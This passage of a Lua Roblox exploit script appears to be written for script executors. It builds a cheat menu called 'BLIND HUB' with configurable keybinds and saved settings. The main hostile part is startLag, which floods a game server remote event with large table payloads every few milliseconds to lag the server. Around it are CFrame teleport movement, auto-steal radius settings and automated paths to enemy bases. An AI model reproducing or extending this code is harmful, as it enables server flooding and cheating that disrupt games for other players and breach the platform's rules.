    return (ok and k) or Enum.KeyCode.V
end
local function applyBind(n)
    toggleKeyName = n or "V"
    toggleKey = nameToKey(toggleKeyName)
    local disp = toggleKeyName
    disp = disp:gsub("^Button","")
    disp = disp:gsub("^DPad","D-")
    disp = disp:gsub("^Thumbstick","TS")
    KeyBtn.Text = disp
end

local function applyAutoPlayBind(n)
    autoPlayKeyName = n or "F"
    local ok,k=pcall(function() return Enum.KeyCode[autoPlayKeyName] end)
    autoPlayKey = (ok and k) or Enum.KeyCode.F
    local disp = autoPlayKeyName
    disp = disp:gsub("^Button","")
    disp = disp:gsub("^DPad","D-")
    disp = disp:gsub("^Thumbstick","TS")
    AutoPlayKeyBtn.Text = disp
end

local SMIN,SMAX=0.6,1.8
local function applyScale(s,silent)
    s=math.clamp(math.floor(s*10+.5)/10,SMIN,SMAX)
    uiScale=s; scaleObj.Scale=s; sfScaleObj.Scale=s; ScaleVal.Text=string.format("%.1fx",s)
    if not silent then sfx("Click") end
end

local GMIN,GMAX=0.5,3.0
local function applyGrabScale(s,silent)
    s=math.clamp(math.floor(s*10+.5)/10,GMIN,GMAX)
    grabScale=s
    GrabScaleVal.Text=string.format("%.1fx",s)
    if BlindHub and BlindHub.setScale then BlindHub.setScale(s) end
    if not silent then sfx("Click") end
end

local function refreshBgGrid()
    for k,b in pairs(bgBtnRef) do
        b.BackgroundColor3=(k==curBgKey) and C.purple or C.input
    end
end
local function applyBg(key,silent)
    curBgKey=key; local id=BG_MAP[key] or ""
    if id=="" then BgImg.Image=""; BgImg.ImageTransparency=1
    else
        BgImg.Image=id; BgImg.ImageTransparency=0.38
        task.spawn(function() pcall(function() ContentProvider:PreloadAsync({BgImg}) end) end)
    end
    refreshBgGrid()
    if not silent then sfx("Click") end
end

local function applyMode(mode, silent)
    packetMode = mode
    if mode == "Normal" then
        tw(NormalModeBtn, {BackgroundColor3 = C.pDeep, BackgroundTransparency = 0.25, TextColor3 = C.pLight}, 0.15)
        tw(CFrameModeBtn, {BackgroundColor3 = C.input, BackgroundTransparency = 0, TextColor3 = C.dim}, 0.15)
    else
        tw(NormalModeBtn, {BackgroundColor3 = C.input, BackgroundTransparency = 0, TextColor3 = C.dim}, 0.15)
        tw(CFrameModeBtn, {BackgroundColor3 = C.pDeep, BackgroundTransparency = 0.25, TextColor3 = C.pLight}, 0.15)
    end
    if not silent then sfx("Click") end
end

local function applyStuds(v, silent)
    v = tonumber(v) or cframeStuds
    cframeStuds = math.clamp(math.floor(v), 1, 500)
    StudsBox.Text = tostring(cframeStuds)
    if not silent then sfx("Click") end
end

local function applyInterval(v, silent)
    v = tonumber(v) or cframeInterval
    cframeInterval = math.clamp(v, 0.01, 5)
    IntervalBox.Text = tostring(cframeInterval)
    if not silent then sfx("Click") end
end

local function clampRadius(v)
    v=tonumber(v); if not v then return stealRadius end
    return math.clamp(math.floor(v),1,500)
end
local function updateRadius()
    stealRadius=clampRadius(RadiusBox.Text); RadiusBox.Text=tostring(stealRadius)
    if BlindHub then BlindHub.setRadius(stealRadius) end
end

local function updateAutoSwitchUI()
    if autoSwitchNormal then
        AutoNormalBtn.Text = "◉  NORMAL ON"
        tw(AutoNormalBtn, {BackgroundColor3 = Color3.fromRGB(18,55,22), BackgroundTransparency = 0.08, TextColor3 = C.green}, 0.2)
    else
        AutoNormalBtn.Text = "AUTO NORMAL"
        tw(AutoNormalBtn, {BackgroundColor3 = C.pDeep, BackgroundTransparency = 0.25, TextColor3 = C.dim}, 0.2)
    end
    if autoSwitchCFrame then
        AutoCFrameBtn.Text = "◉  CFRAME ON"
        tw(AutoCFrameBtn, {BackgroundColor3 = Color3.fromRGB(18,55,22), BackgroundTransparency = 0.08, TextColor3 = C.green}, 0.2)
    else
        AutoCFrameBtn.Text = "AUTO CFRAME"
        tw(AutoCFrameBtn, {BackgroundColor3 = C.pDeep, BackgroundTransparency = 0.25, TextColor3 = C.dim}, 0.2)
    end
end

saveConfig = function()
    updateInt()
    local cfg={Version=CFG_VER,Intensity=intensity,Keybind=toggleKeyName,
               UIScale=uiScale,BgImageKey=curBgKey,AutoSteal=autoStealOn,
               StealRadius=stealRadius,GrabScale=grabScale,
               PacketMode=packetMode,CFrameStuds=cframeStuds,CFrameInterval=cframeInterval,
               AutoSwitchNormal=autoSwitchNormal,AutoSwitchCFrame=autoSwitchCFrame,
               HidePower=hidePower, AutoPlaySpeed=autoPlaySpeed, AutoPlayKey=autoPlayKeyName}
    if dragMain and dragSf then
        local x,y=dragMain.get(); cfg.PX=x; cfg.PY=y
        local sx,sy=dragSf.get(); cfg.SFX=sx; cfg.SFY=sy
    end
    if writefile then
        local ok=pcall(function() writefile(CONFIG_FILE,HttpService:JSONEncode(cfg)) end)
        if ok then sfx("Saved") else sfx("Err") end
    end
end

local function loadConfig()
    local sx,sy=20,100
    local sfxPosX, sfxPosY = 400, 100
    if not readfile then return sx,sy,sfxPosX,sfxPosY end
    local ok,fc=pcall(readfile,CONFIG_FILE)
    if not ok or not fc or fc=="" then return sx,sy,sfxPosX,sfxPosY end
    local ok2,cfg=pcall(function() return HttpService:JSONDecode(fc) end)
    if ok2 and type(cfg)=="table" then
        if cfg.Version~=CFG_VER then
            if delfile then pcall(delfile,CONFIG_FILE) end; return sx,sy,sfxPosX,sfxPosY
        end
        if tonumber(cfg.Intensity) then intensity=clampInt(cfg.Intensity); refreshIntDisplay() end
        if type(cfg.Keybind)=="string" and cfg.Keybind~="" then applyBind(cfg.Keybind) end
        if tonumber(cfg.UIScale) then applyScale(cfg.UIScale,true) end
        if tonumber(cfg.GrabScale) then applyGrabScale(cfg.GrabScale,true) end
        if type(cfg.BgImageKey)=="string" and BG_MAP[cfg.BgImageKey]~=nil then
            curBgKey=cfg.BgImageKey
            local id=BG_MAP[curBgKey] or ""
            if id=="" then BgImg.Image=""; BgImg.ImageTransparency=1
            else BgImg.Image=id; BgImg.ImageTransparency=0.38 end
        end
        if type(cfg.AutoSteal) == "boolean" then
            autoStealOn = cfg.AutoSteal
            setAutoStealUI(autoStealOn)
        end
        if tonumber(cfg.StealRadius) then
            stealRadius=clampRadius(cfg.StealRadius); RadiusBox.Text=tostring(stealRadius)
        end
        if type(cfg.PacketMode)=="string" and (cfg.PacketMode=="Normal" or cfg.PacketMode=="CFrame") then
            applyMode(cfg.PacketMode, true)
        end
        if tonumber(cfg.CFrameStuds) then applyStuds(cfg.CFrameStuds, true) end
        if tonumber(cfg.CFrameInterval) then applyInterval(cfg.CFrameInterval, true) end
        if type(cfg.AutoSwitchNormal)=="boolean" then autoSwitchNormal=cfg.AutoSwitchNormal end
        if type(cfg.AutoSwitchCFrame)=="boolean" then autoSwitchCFrame=cfg.AutoSwitchCFrame end
        if autoSwitchNormal and autoSwitchCFrame then autoSwitchCFrame=false end
        if type(cfg.HidePower)=="boolean" then hidePower=cfg.HidePower end
        if tonumber(cfg.AutoPlaySpeed) then autoPlaySpeed = math.clamp(tonumber(cfg.AutoPlaySpeed), 1, 500); AutoPlaySpeedBox.Text = tostring(autoPlaySpeed) end
        if type(cfg.AutoPlayKey)=="string" and cfg.AutoPlayKey~="" then applyAutoPlayBind(cfg.AutoPlayKey) end
        if tonumber(cfg.PX) and tonumber(cfg.PY) then sx,sy=tonumber(cfg.PX),tonumber(cfg.PY) end
        if tonumber(cfg.SFX) and tonumber(cfg.SFY) then sfxPosX,sfxPosY=tonumber(cfg.SFX),tonumber(cfg.SFY) end
    end
    return sx,sy,sfxPosX,sfxPosY
end

local function findEvent()
    local ok,net=pcall(function() return RS:WaitForChild("Packages",3):WaitForChild("Net",3) end)
    if not ok or not net then return nil end
    local k=net:GetChildren()
    if #k>=6 then return k[6] end
end
local Event=findEvent()

local function stopPulse()
    if pulseThread then pcall(task.cancel,pulseThread); pulseThread=nil end
    tw(StartBtn,{BackgroundColor3=C.pDeep,BackgroundTransparency=0.25,TextColor3=C.pLight},.15)
    StartBtn.Text="ACTIVATE"
end
local function startPulse()
    stopPulse(); StartBtn.Text="◉  ACTIVE"
    pulseThread=task.spawn(function()
        local ph=false
        while lagging do
            ph=not ph
            tw(StartBtn,{
                BackgroundColor3=ph and Color3.fromRGB(18,55,22) or C.pDeep,
                BackgroundTransparency=ph and 0.08 or 0.22,
                TextColor3=ph and C.green or C.greenDim,
            },.5,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut)
            task.wait(.5)
        end
    end)
end

local function startLag()
    if lagging then return end
    updateInt()
    lagging=true
    startPulse()
    sfx("Start")
    if Event then
        local payload=table.create(intensity,function()end)
        lagThread=task.spawn(function()
            while lagging do
                for _=1,3 do pcall(function() Event:FireServer(payload) end) end
                task.wait(.01)
            end
        end)
    end
    cframeThread=task.spawn(function()
        while lagging do
            if packetMode == "CFrame" and not autoLeftOn and not autoRightOn then
                local char = LP.Character
                if char then
                    local hum = char:FindFirstChildOfClass("Humanoid")
                    local hrp = char:FindFirstChild("HumanoidRootPart")
                    if hum and hrp then
                        local md = hum.MoveDirection
                        if md.Magnitude > 0 then
                            hrp.CFrame = hrp.CFrame + md * cframeStuds
                        end
                    end
                end
            end
            task.wait(cframeInterval)
        end
    end)
end

local function stopLag()
    if not lagging then return end
    lagging=false
    if lagThread then pcall(task.cancel,lagThread); lagThread=nil end
    if cframeThread then pcall(task.cancel,cframeThread); cframeThread=nil end
    stopPulse()
    sfx("Stop")
end

local function applyImpulseForVelocity(part, targetVelocity)
    if not part or not part:IsA("BasePart") then return end
    local delta = targetVelocity - part.AssemblyLinearVelocity
    part:ApplyImpulse(delta * part.AssemblyMass)
end

local function applyImpulseZero(part)
    if not part or not part:IsA("BasePart") then return end
    part:ApplyImpulse(-part.AssemblyLinearVelocity * part.AssemblyMass)
end

local function isRagdollState(hum)
    if not hum then return true end
    local st = hum:GetState()
    return hum.PlatformStand
        or st == Enum.HumanoidStateType.Physics
        or st == Enum.HumanoidStateType.Ragdoll
        or st == Enum.HumanoidStateType.FallingDown
end

local function waitForCarryAnimation(callback)
    if carryAnimConn then carryAnimConn:Disconnect(); carryAnimConn = nil end
    local char = LP.Character
    if not char then return end
    local hum = char:FindFirstChildOfClass("Humanoid")
    if not hum then return end
    local animator = hum:FindFirstChildOfClass("Animator")
    if not animator then return end
    carryAnimConn = animator.AnimationPlayed:Connect(function(track)
        local aid = track.Animation and track.Animation.AnimationId or ""
        if string.find(aid, CARRY_ANIM_ID, 1, true) then
            if carryAnimConn then carryAnimConn:Disconnect(); carryAnimConn = nil end
            callback()
        end
    end)
end

local function runPathSequence(points, onArrive)
    local idx = 1
    return RunService.Heartbeat:Connect(function(dt)
        local char = LP.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end
        if isRagdollState(hum) then
            hum:Move(Vector3.zero, false)
            return
        end
        local target = points[idx]
        local flatTarget = Vector3.new(target.X, hrp.Position.Y, target.Z)
        if (flatTarget - hrp.Position).Magnitude < 1 then
            if idx < #points then
                idx = idx + 1
                target = points[idx]
            else
                hum:Move(Vector3.zero, false)
                applyImpulseZero(hrp)
                onArrive()
                return
            end
        end
        local d = target - hrp.Position
        local flat = Vector3.new(d.X, 0, d.Z)
        if flat.Magnitude < 0.01 then return end
        local mv = flat.Unit
        hum:Move(mv, false)
        
        local currentVel = hrp.AssemblyLinearVelocity
        hrp.AssemblyLinearVelocity = Vector3.new(mv.X * autoPlaySpeed, currentVel.Y, mv.Z * autoPlaySpeed)
    end)
end

local function stopAutoLeft()
    autoLeftOn = false
    if leftConn then leftConn:Disconnect(); leftConn = nil end
    if carryAnimConn then carryAnimConn:Disconnect(); carryAnimConn = nil end
    local char = LP.Character
    local hum = char and char:FindFirstChildOfClass("Humanoid")
    if hum then hum:Move(Vector3.zero, false) end
end

local function stopAutoRight()
    autoRightOn = false
    if rightConn then rightConn:Disconnect(); rightConn = nil end
    if carryAnimConn then carryAnimConn:Disconnect(); carryAnimConn = nil end
    local char = LP.Character
    local hum = char and char:FindFirstChildOfClass("Humanoid")
    if hum then hum:Move(Vector3.zero, false) end
end

local function getEnemyPath()
    local myPlotZ = nil
    local plots = workspace:FindFirstChild("Plots")
    
    if plots then
        for _, plot in ipairs(plots:GetChildren()) do
            if plot:IsA("Model") then
                local sign = plot:FindFirstChild("PlotSign")
                if sign then
                    local yourBase = sign:FindFirstChild("YourBase")
                    if yourBase then
                        local isEnabled = false
                        if yourBase:IsA("BillboardGui") then
                            isEnabled = yourBase.Enabled
                        elseif yourBase:IsA("TextLabel") or yourBase:IsA("Frame") then
                            isEnabled = yourBase.Visible
                        end
                        
                        if isEnabled then
                            local basePart = plot:FindFirstChild("Base")
                            if basePart and basePart:IsA("BasePart") then
                                myPlotZ = basePart.Position.Z
                            else
                                for _, p in ipairs(plot:GetDescendants()) do
                                    if p:IsA("BasePart") then myPlotZ = p.Position.Z; break end
                                end
                            end
                            break
                        end
                    end
                end
            end
        end
    end

    if not myPlotZ then
        local char = LP.Character
        local hrp = char and char:FindFirstChild("HumanoidRootPart")
        if hrp then myPlotZ = hrp.Position.Z end
    end

    if myPlotZ then
        if myPlotZ > 50 then
            return {AP_R1, AP_R2}, {AP_R_SIDE, AP_R_COLLECT}
        else
            return {AP_L1, AP_L2}, {AP_L_SIDE, AP_L_COLLECT}
        end
    end

    return {AP_R1, AP_R2}, {AP_R_SIDE, AP_R_COLLECT}
end

local function startAutoLeft()
    stopAutoRight()
    stopAutoLeft()
    autoLeftOn = true
    if not lagging then startLag() end
    
    local p1, p2 = getEnemyPath()
    
    leftConn = runPathSequence(p1, function()
        if leftConn then leftConn:Disconnect(); leftConn = nil end
        if lagging then stopLag() end
        waitForCarryAnimation(function()
            if not autoLeftOn then return end
            if not lagging then startLag() end
            leftConn = runPathSequence(p2, function()
                if leftConn then leftConn:Disconnect(); leftConn = nil end
                if lagging then stopLag() end
                autoLeftOn = false
            end)
        end)
    end)
end

local function startAutoRight()
    stopAutoLeft()
    stopAutoRight()
    autoRightOn = true
    if not lagging then startLag() end
    
    local p1, p2 = getEnemyPath()
    
    rightConn = runPathSequence(p1, function()
        if rightConn then rightConn:Disconnect(); rightConn = nil end
        if lagging then stopLag() end
        waitForCarryAnimation(function()
            if not autoRightOn then return end
            if not lagging then startLag() end
            rightConn = runPathSequence(p2, function()
                if rightConn then rightConn:Disconnect(); rightConn = nil end
                if lagging then stopLag() end
                autoRightOn = false
            end)
        end)
    end)
end

local function hov(b,isStart)
    b.MouseEnter:Connect(function()
        if not(isStart and lagging) then
            if isStart then tw(b,{BackgroundTransparency=0.1},.1)
            else tw(b,{BackgroundColor3=C.hover},.1) end
        end; sfx("Hover")
    end)
    b.MouseLeave:Connect(function()
        if not(isStart and lagging) then
            if isStart then tw(b,{BackgroundTransparency=0.25},.1)
            else tw(b,{BackgroundColor3=C.input},.1) end
        end
    end)
end
for _,b in ipairs({Minus,Plus,KeyBtn,SettingsBtn,CollapseBtn,SfBackBtn,AutoPlayBtn,AutoPlayKeyBtn}) do hov(b) end
hov(StartBtn,true)

local function openSf()
    if settingsOpen then return end; settingsOpen=true; sfx("Click")

    local mx, my = 20, 100
    if dragMain then
        local gx, gy = dragMain.get()
        mx = gx or 20
        my = gy or 100
    end

    local sw, sh = gui.AbsoluteSize.X, gui.AbsoluteSize.Y
    if sw < 10 or sh < 10 then
        local cam = workspace.CurrentCamera
        if cam then sw, sh = cam.ViewportSize.X, cam.ViewportSize.Y
        else sw, sh = 1280, 720 end
    end

    local effScale = uiScale
    local sfW = SF_W * effScale
    local sfH = SF_H * effScale
    if sfW > sw - 16 or sfH > sh - 16 then
        effScale = math.max(0.4, math.min(uiScale, (sw - 16) / SF_W, (sh - 16) / SF_H))
        sfW = SF_W * effScale
        sfH = SF_H * effScale
    end
    sfCurrentScale = effScale

    local targetX = mx + (FW * uiScale) + 10
    local targetY = my
    if targetX + sfW > sw then targetX = mx - sfW - 10 end
    if targetX < 0 or targetX + sfW > sw then
        targetX = math.max(0, (sw - sfW) / 2)
    end
    if targetY + sfH > sh then targetY = math.max(0, sh - sfH) end
    if targetY < 0 then targetY = 0 end

    SfPanel.Position = UDim2.fromOffset(math.floor(targetX), math.floor(targetY))
    SfPanel.Visible = true
    SfFadeGroup.GroupTransparency = 1
    sfScaleObj.Scale = effScale * 0.9
    tw(SfFadeGroup, {GroupTransparency = 0}, 0.25)
    tw(sfScaleObj, {Scale = effScale}, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
end

local function closeSf()
    if not settingsOpen then return end; settingsOpen=false; sfx("Click")
    tw(SfFadeGroup, {GroupTransparency = 1}, 0.2)
    tw(sfScaleObj, {Scale = sfCurrentScale * 0.9}, 0.2)
    task.delay(0.2, function() SfPanel.Visible = false end)
    saveConfig()
end

SettingsBtn.MouseButton1Click:Connect(function()
    if settingsOpen then closeSf() else openSf() end
end)

SfBackBtn.MouseButton1Click:Connect(closeSf)

IntBox.FocusLost:Connect(function() updateInt(); sfx("Click"); saveConfig() end)
Minus.MouseButton1Click:Connect(function() updateInt(); setInt(intensity-1000); saveConfig() end)
Plus.MouseButton1Click:Connect(function()  updateInt(); setInt(intensity+1000); saveConfig() end)
StartBtn.MouseButton1Click:Connect(function() sfx("Click"); if lagging then stopLag() else startLag() end end)

AutoPlayBtn.MouseButton1Click:Connect(function()
    sfx("Click")
    if autoLeftOn or autoRightOn then
        stopAutoLeft()
        stopAutoRight()
    else
        startAutoRight()
    end
end)

AutoPlayKeyBtn.MouseButton1Click:Connect(function()
    if listeningAutoPlayKey then return end; listeningAutoPlayKey=true
    AutoPlayKeyBtn.Text="⌨/🎮 press input..."; tw(AutoPlayKeyBtn,{BackgroundColor3=C.pDeep},.15); sfx("Key")
end)

AutoPlaySpeedBox.FocusLost:Connect(function()
    autoPlaySpeed = math.clamp(tonumber(AutoPlaySpeedBox.Text) or 60, 1, 500)
    AutoPlaySpeedBox.Text = tostring(autoPlaySpeed)
    sfx("Click")
    saveConfig()
end)

ScaleMinus.MouseButton1Click:Connect(function() applyScale(uiScale-.1); saveConfig() end)
ScalePlus.MouseButton1Click:Connect(function()  applyScale(uiScale+.1); saveConfig() end)
ResetBtn.MouseButton1Click:Connect(function() applyScale(1.0); saveConfig() end)

GrabScaleMinus.MouseButton1Click:Connect(function() applyGrabScale(grabScale-.1); saveConfig() end)
GrabScalePlus.MouseButton1Click:Connect(function()  applyGrabScale(grabScale+.1); saveConfig() end)

for _,b in ipairs({ScaleMinus,ScalePlus,ResetBtn,GrabScaleMinus,GrabScalePlus}) do
    b.MouseEnter:Connect(function() tw(b,{BackgroundColor3=C.hover},.1); sfx("Hover") end)
    b.MouseLeave:Connect(function() tw(b,{BackgroundColor3=C.input},.1) end)
end

NormalModeBtn.MouseButton1Click:Connect(function() applyMode("Normal"); saveConfig() end)
CFrameModeBtn.MouseButton1Click:Connect(function() applyMode("CFrame"); saveConfig() end)
NormalModeBtn.MouseEnter:Connect(function()
    if packetMode ~= "Normal" then tw(NormalModeBtn, {BackgroundColor3 = C.hover}, .1) end
    sfx("Hover")
end)
NormalModeBtn.MouseLeave:Connect(function()
    if packetMode ~= "Normal" then tw(NormalModeBtn, {BackgroundColor3 = C.input}, .1) end
end)
CFrameModeBtn.MouseEnter:Connect(function()
    if packetMode ~= "CFrame" then tw(CFrameModeBtn, {BackgroundColor3 = C.hover}, .1) end
    sfx("Hover")
end)
CFrameModeBtn.MouseLeave:Connect(function()
    if packetMode ~= "CFrame" then tw(CFrameModeBtn, {BackgroundColor3 = C.input}, .1) end
end)

StudsBox.FocusLost:Connect(function() applyStuds(StudsBox.Text); saveConfig() end)
IntervalBox.FocusLost:Connect(function() applyInterval(IntervalBox.Text); saveConfig() end)
RadiusBox.FocusLost:Connect(function() updateRadius(); saveConfig() end)

AutoNormalBtn.MouseButton1Click:Connect(function()
    sfx("Click")
    autoSwitchNormal = not autoSwitchNormal
    if autoSwitchNormal then autoSwitchCFrame = false end
    updateAutoSwitchUI()
    sfx(autoSwitchNormal and "Start" or "Stop")
    saveConfig()
end)
AutoNormalBtn.MouseEnter:Connect(function()
    if not autoSwitchNormal then tw(AutoNormalBtn, {BackgroundColor3 = C.hover}, .1) end
    sfx("Hover")
end)
AutoNormalBtn.MouseLeave:Connect(function()
    if not autoSwitchNormal then tw(AutoNormalBtn, {BackgroundColor3 = C.pDeep}, .1) end
end)

AutoCFrameBtn.MouseButton1Click:Connect(function()
    sfx("Click")
    autoSwitchCFrame = not autoSwitchCFrame
    if autoSwitchCFrame then autoSwitchNormal = false end
    updateAutoSwitchUI()
    sfx(autoSwitchCFrame and "Start" or "Stop")
    saveConfig()
end)
AutoCFrameBtn.MouseEnter:Connect(function()
    if not autoSwitchCFrame then tw(AutoCFrameBtn, {BackgroundColor3 = C.hover}, .1) end
    sfx("Hover")
end)
AutoCFrameBtn.MouseLeave:Connect(function()
    if not autoSwitchCFrame then tw(AutoCFrameBtn, {BackgroundColor3 = C.pDeep}, .1) end
end)

HidePowerBtn.MouseButton1Click:Connect(function()
    sfx("Click")
    hidePower = not hidePower
    applyHidePowerUI(false)
    sfx(hidePower and "Start" or "Stop")
    saveConfig()
end)
HidePowerBtn.MouseEnter:Connect(function()
    if not hidePower then tw(HidePowerBtn, {BackgroundColor3 = C.hover}, .1) end
    sfx("Hover")
end)
HidePowerBtn.MouseLeave:Connect(function()
    if not hidePower then tw(HidePowerBtn, {BackgroundColor3 = C.pDeep}, .1) end
end)

for i,key in ipairs(BG_KEYS) do
    local id=BG_MAP[key]
    local btn=Instance.new("TextButton")
    btn.Size=UDim2.new(0,46,0,46); btn.BackgroundColor3=C.input; btn.BorderSizePixel=0
    btn.Text=(id=="") and "✕" or ""; btn.Font=Enum.Font.GothamBold
    btn.TextSize=10; btn.TextColor3=C.white; btn.AutoButtonColor=false
    btn.ZIndex=13; btn.LayoutOrder=i; btn.Parent=BgGrid; corner(btn,8)
    bgBtnRef[key]=btn
    if id~="" then
        local img=Instance.new("ImageLabel",btn)
        img.Size=UDim2.new(1,-4,1,-4); img.Position=UDim2.new(0,2,0,2)
        img.BackgroundTransparency=1; img.Image=id; img.ZIndex=14
        img.ScaleType=Enum.ScaleType.Crop; corner(img,6)
    end
    btn.MouseEnter:Connect(function() if key~=curBgKey then tw(btn,{BackgroundColor3=C.hover},.1) end; sfx("Hover") end)
    btn.MouseLeave:Connect(function() if key~=curBgKey then tw(btn,{BackgroundColor3=C.input},.1) end end)
    btn.MouseButton1Click:Connect(function() applyBg(key); saveConfig() end)
end

KeyBtn.MouseButton1Click:Connect(function()
    if listeningKey then return end; listeningKey=true
    KeyBtn.Text="⌨/🎮 press input..."; tw(KeyBtn,{BackgroundColor3=C.pDeep},.15); sfx("Key")
end)
local function isGamepadInput(t)
    return t==Enum.UserInputType.Gamepad1 or t==Enum.UserInputType.Gamepad2
        or t==Enum.UserInputType.Gamepad3 or t==Enum.UserInputType.Gamepad4
        or t==Enum.UserInputType.Gamepad5 or t==Enum.UserInputType.Gamepad6
        or t==Enum.UserInputType.Gamepad7 or t==Enum.UserInputType.Gamepad8
end

UIS.InputBegan:Connect(function(inp,gpe)
    if listeningKey then
        local ut = inp.UserInputType
        local kc = inp.KeyCode
        if (ut==Enum.UserInputType.Keyboard or isGamepadInput(ut)) and kc~=Enum.KeyCode.Unknown then
            listeningKey=false
            applyBind(kc.Name)
            tw(KeyBtn,{BackgroundColor3=C.input},.15)
            sfx("Key"); saveConfig()
        end
        return
    end
    if listeningAutoPlayKey then
        local ut = inp.UserInputType
        local kc = inp.KeyCode
        if (ut==Enum.UserInputType.Keyboard or isGamepadInput(ut)) and kc~=Enum.KeyCode.Unknown then
            listeningAutoPlayKey = false
            applyAutoPlayBind(kc.Name)
            tw(AutoPlayKeyBtn,{BackgroundColor3=C.input},.15)
            sfx("Key"); saveConfig()
        end
        return
    end
    if gpe and not isGamepadInput(inp.UserInputType) then return end
    if inp.KeyCode==toggleKey and tick()-startTime>1 then
        sfx("Toggle"); if lagging then stopLag() else startLag() end
    elseif inp.KeyCode==autoPlayKey and tick()-startTime>1 then
        sfx("Click")
        if autoLeftOn or autoRightOn then
            stopAutoLeft()
            stopAutoRight()
        else
            startAutoRight()
        end
    end
end)

CollapseBtn.MouseButton1Click:Connect(function()
    collapsed=not collapsed; sfx("Click")
    if collapsed then
        CollapseBtn.Text="-"
        tw(Main,{Size=UDim2.new(0,FW,0,MH)},.25,Enum.EasingStyle.Quad,Enum.EasingDirection.In)
        task.delay(.12,function()
            PowerLabel.Visible = false
            IntRow.Visible     = false
            Stripe.Visible     = false
        end)
    else
        CollapseBtn.Text="−"
        PowerLabel.Visible = true
        IntRow.Visible     = true
        Stripe.Visible     = true
        tw(Main,{Size=UDim2.new(0,FW,0,FH)},.32,Enum.EasingStyle.Back,Enum.EasingDirection.Out)
    end
    if dragMain then dragMain.reclamp() end
end)

local function scrSz()
    local s=gui.AbsoluteSize
    if s.X<10 or s.Y<10 then
        local cam=workspace.CurrentCamera
        if cam then return cam.ViewportSize.X,cam.ViewportSize.Y end
        return 1280,720
    end; return s.X,s.Y
end

local function makeDrag(handle,frame,szFn,sx,sy,onSave)
    local d={}; local cx,cy,tx,ty=sx,sy,sx,sy; local drag=false; local ms,ox,oy
    local function clamp(x,y)
        local sw,sh=scrSz(); local w,h=szFn()
        return math.clamp(x,0,math.max(0,sw-w)),math.clamp(y,0,math.max(0,sh-h))
    end
    local function apply() frame.Position=UDim2.fromOffset(math.floor(cx+.5),math.floor(cy+.5)) end
    function d.set(x,y) tx,ty=clamp(x,y); cx,cy=tx,ty; apply() end
    function d.reclamp() tx,ty=clamp(tx,ty) end
    function d.get() return tx,ty end
    apply()
    handle.InputBegan:Connect(function(inp)
        if inp.UserInputType==Enum.UserInputType.MouseButton1 or inp.UserInputType==Enum.UserInputType.Touch then
            drag=true; ms=inp.Position; ox,oy=tx,ty
            inp.Changed:Connect(function()
                if inp.UserInputState==Enum.UserInputState.End then
                    drag=false; tx,ty=clamp(tx,ty); if onSave then onSave(tx,ty) end
                end
            end)
        end
    end)
    UIS.InputChanged:Connect(function(inp)
        if drag and (inp.UserInputType==Enum.UserInputType.MouseMovement or inp.UserInputType==Enum.UserInputType.Touch) then
            local dv=inp.Position-ms; tx,ty=clamp(ox+dv.X,oy+dv.Y)
        end
    end)
    RunService.RenderStepped:Connect(function(dt)
        if not frame.Parent then return end
        local dx,dy=tx-cx,ty-cy
        if dx*dx+dy*dy>.04 then
            local a=1-math.exp(-dt*30); cx=cx+dx*a; cy=cy+dy*a; apply()
        elseif cx~=tx or cy~=ty then cx,cy=tx,ty; apply() end
    end)
    return d
end

local loadedSx, loadedSy, loadedSfxX, loadedSfxY = loadConfig()
refreshBgGrid()
updateAutoSwitchUI()
applyHidePowerUI(true)

scaleObj.Scale = 0.8
tw(scaleObj, {Scale = uiScale}, 0.6, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
tw(FadeGroup,{GroupTransparency=0},.5,Enum.EasingStyle.Quad,Enum.EasingDirection.Out)
stopPulse()

local ANIM_SWITCH_ID = "71186871415348"
local animConn, animStopConn
local modeBeforeAnim = nil

local function watchAnimations(character)
    if animConn     then animConn:Disconnect();     animConn=nil     end
    if animStopConn then animStopConn:Disconnect(); animStopConn=nil end

    if modeBeforeAnim then
        applyMode(modeBeforeAnim)
        modeBeforeAnim = nil
        saveConfig()
    end

    local hum = character:WaitForChild("Humanoid", 10)
    if not hum then return end
    local animator = hum:WaitForChild("Animator", 10)
    if not animator then return end

    animConn = animator.AnimationPlayed:Connect(function(track)
        local aid = (track.Animation and track.Animation.AnimationId) or ""
        if not string.find(aid, ANIM_SWITCH_ID, 1, true) then return end

        local switched = false

        if autoSwitchNormal and packetMode ~= "Normal" then
            if not modeBeforeAnim then modeBeforeAnim = packetMode end
            applyMode("Normal")
            saveConfig()
            switched = true
        elseif autoSwitchCFrame and packetMode ~= "CFrame" then
            if not modeBeforeAnim then modeBeforeAnim = packetMode end
            applyMode("CFrame")
            saveConfig()
            switched = true
        end

        if switched then
            if animStopConn then animStopConn:Disconnect() end
            animStopConn = track.Stopped:Connect(function()
                if modeBeforeAnim then
                    applyMode(modeBeforeAnim)
                    modeBeforeAnim = nil
                    saveConfig()
                end
                if animStopConn then animStopConn:Disconnect(); animStopConn=nil end
            end)
        end
    end)
end

LP.CharacterAdded:Connect(function(char)
    stopAutoLeft()
    stopAutoRight()
    task.wait(0.5)
    watchAnimations(char)
end)
if LP.Character then task.spawn(function() watchAnimations(LP.Character) end) end

local function buildBlindHub()
    local BPlayers          = game:GetService("Players")
    local BUserInputService = game:GetService("UserInputService")
    local BTweenService     = game:GetService("TweenService")
    local BRunService       = game:GetService("RunService")
    local BHttpService      = game:GetService("HttpService")
    local BLP               = BPlayers.LocalPlayer

    local BAR_TITLE              = "BLIND HUB"
    local autoNotifyEnabled      = true
    local autoStealEnabled       = false

    local FAST_DURATION = 0.2
    local SLOW_DURATION = 1.3
    local SLOW_AT       = 0.999
    local CONFIG_FILE_B = "BlindHub_Config.json"

    local envB  = (getgenv and getgenv()) or _G
    local _synB = rawget(envB, "syn") or rawget(_G, "syn")
    local ace_readfile  = readfile  or (_synB and _synB.readfile)
    local ace_writefile = writefile or (_synB and _synB.writefile)
    local ace_isfile    = isfile    or (_synB and _synB.isfile) or function(p)
        local ok, r = pcall(ace_readfile, p); return ok and r ~= nil
    end
    local canSave = type(ace_readfile) == "function" and type(ace_writefile) == "function"
    local getconnB = getconnections or get_signal_cons or getconnects or (_synB and _synB.get_signal_cons)

    local PURPLE_MAIN  = Color3.fromRGB(140, 75, 255)
    local PURPLE_LIGHT = Color3.fromRGB(190, 130, 255)
    local PURPLE_DARK  = Color3.fromRGB(95, 55, 175)
